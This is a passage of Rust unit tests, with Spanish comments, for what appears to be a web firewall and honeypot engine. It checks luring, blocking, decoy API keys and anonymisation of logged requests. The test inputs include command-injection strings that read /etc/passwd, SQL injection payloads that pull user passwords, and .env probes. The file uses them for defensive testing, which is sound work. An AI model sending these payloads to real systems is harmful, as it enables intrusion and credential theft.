        // pero lo que intenta también cuenta, según lo grave
        assert!(lure("8.8.5.1", "/.env").is_some());
        set("attack:medium", store::Lured::None);
        assert!(lure("8.8.5.1", "/.env").is_none());
        assert!(lure("8.8.5.1", "/x?c=;cat%20/etc/passwd").is_some());
        assert!(lure("8.8.5.9", "/.env").is_none());
        assert!(lure("8.8.5.2", "/.env").is_some());
        // sus rutas, a cualquiera
        assert!(lure("8.8.5.1", "/viejo/x").unwrap().bait);
        // los ataques, solo a quien quedó bloqueado: el dudoso, que solo se rechaza, recibe el 403
        let doubtful = "/?q=1%20OR%201=1";
        assert!(lure("8.8.5.5", doubtful).is_some());
        set("attack:high", store::Lured::Blocked);
        assert!(lure("8.8.5.3", doubtful).is_none());
        assert!(
            lure(
                "8.8.5.3",
                "/?id=1%20union%20select%20user,pass%20from%20users"
            )
            .is_some()
        );
        // una regla propia que solo rechaza
        let own = |act: &str| {
            let r = ask(&e, 0, "8.8.5.4", "/x");
            let seen = Seen {
                kind: rules::CUSTOM.into(),
                rule: "Raspadores".into(),
                ..Seen::plain("attack", act == "deny")
            };
            e.lure(&r, &seen, None)
        };
        let custom = crate::store::Custom {
            id: "c1".into(),
            name: "Raspadores".into(),
            code: String::new(),
            conditions: Value::Null,
            trusted: false,
            mode: Mode::Deny,
            at: 0,
        };
        e.store()
            .state
            .apps
            .get_mut("a")
            .unwrap()
            .custom
            .push(custom);
        assert!(own("deny").is_none());
        set("custom:c1", store::Lured::All);
        let bite = own("deny").unwrap();
        assert!(bite.sent && !bite.person);
        assert!(own("log").is_none());
    }

    #[test]
    fn una_api_de_la_app_no_se_imita() {
        let e = engine(LURED);
        pot(&e, "a", &[]);
        assert!(!e.uses("a", "/graphql"));
        let other = engine(LURED);
        for _ in 0..6 {
            other.stats().done(crate::stats::Done {
                app: "a",
                ip: String::new(),
                method: "POST",
                uri: "/graphql",
                agent: "",
                status: Some(200),
                ms: None,
                place: None,
                who: None,
                sends: None,
                seen: Seen::plain("clean", false),
            });
        }
        assert!(other.uses("a", "/graphql?x=1") && !other.uses("b", "/graphql"));
        assert!(!other.uses("a", "/carrito"));
    }

    #[test]
    fn un_ataque_claro_cae_y_lo_demas_no() {
        let e = engine(LURED);
        pot(&e, "a", &["/viejo/*"]);
        let go = |ip: &str, uri: &str| {
            let r = ask(&e, 0, ip, uri);
            let (verdict, seen) = e.check(&r);
            (verdict, e.lure(&r, &seen, None))
        };
        assert!(go("8.8.4.1", "/x?id=1%27%20or%201=1--").1.is_some());
        // el ataque manda sobre la ruta conocida que lo trae
        let bite = go("8.8.4.3", "/index.php?cmd=;cat%20/etc/passwd")
            .1
            .unwrap();
        assert!(
            bite.kind == "rce" || bite.kind == "traversal",
            "{}",
            bite.kind
        );
        assert_eq!(go("8.8.4.4", "/index.php").1.unwrap().kind, "probe");
        assert_eq!(go("8.8.4.2", "/carrito").0, Verdict::Pass);
        assert!(go("8.8.4.2", "/viejo/panel").1.unwrap().bait);
        // su ruta no bloquea la IP: pudo ser un enlace viejo
        assert_eq!(go("8.8.4.2", "/carrito").0, Verdict::Pass);
        // sin tráfico que contestar no hay honeypot
        assert!(!engine("").lures(&engine("").config.apps[0]));
    }

    #[test]
    fn la_llave_señuelo_bloquea_en_cualquier_proyecto() {
        let e = engine(LURED);
        let caller = crate::honeypot::Caller {
            app: "a",
            private: false,
            net: ip::parse_net("8.8.5.1").unwrap(),
            method: "GET",
            uri: "/.env",
            agent: "curl",
            host: "a.co",
            headers: vec![],
            body: None,
        };
        let bite = Bite {
            kind: "probe".into(),
            ..Bite::default()
        };
        let said = e.honeypot.answer(&caller, &bite, false).unwrap();
        let env = String::from_utf8(said.fake.body).unwrap();
        let key = env
            .lines()
            .find_map(|l| l.strip_prefix("API_KEY="))
            .unwrap();
        // en otro proyecto, sin honeypot, y desde otra IP
        let mut headers = HeaderMap::new();
        headers.insert("x-api-key", key.parse().unwrap());
        let mut r = ask(&e, 1, "8.8.5.2", "/v1/datos");
        r.headers = Some(&headers);
        assert_eq!(e.check(&r).0, Verdict::Deny);
        assert_eq!(go(&e, "8.8.5.2", "/"), Verdict::Deny);
        let events = &e.store().events;
        assert_eq!(events.back().unwrap().rule, rules::DECOY);
        let list = e.honeypot.list("a", "", "", None, 9, Some(720));
        assert_eq!(list["visits"][0]["used"][0]["ip"], "8.8.5.2");
    }

    #[test]
    fn lo_que_se_enseña_no_dice_de_quien_es() {
        let mut lesson = crate::honeypot::lesson(
            "GET",
            "/x?next=https://app.mitienda.com.co/a&n=3001234567",
            "",
            "bot",
        );
        crate::honeypot::anonymous(&mut lesson, &["*.mitienda.com.co".into()]);
        assert_eq!(lesson.query, "next=https://app.example/a&n=0");
    }
}
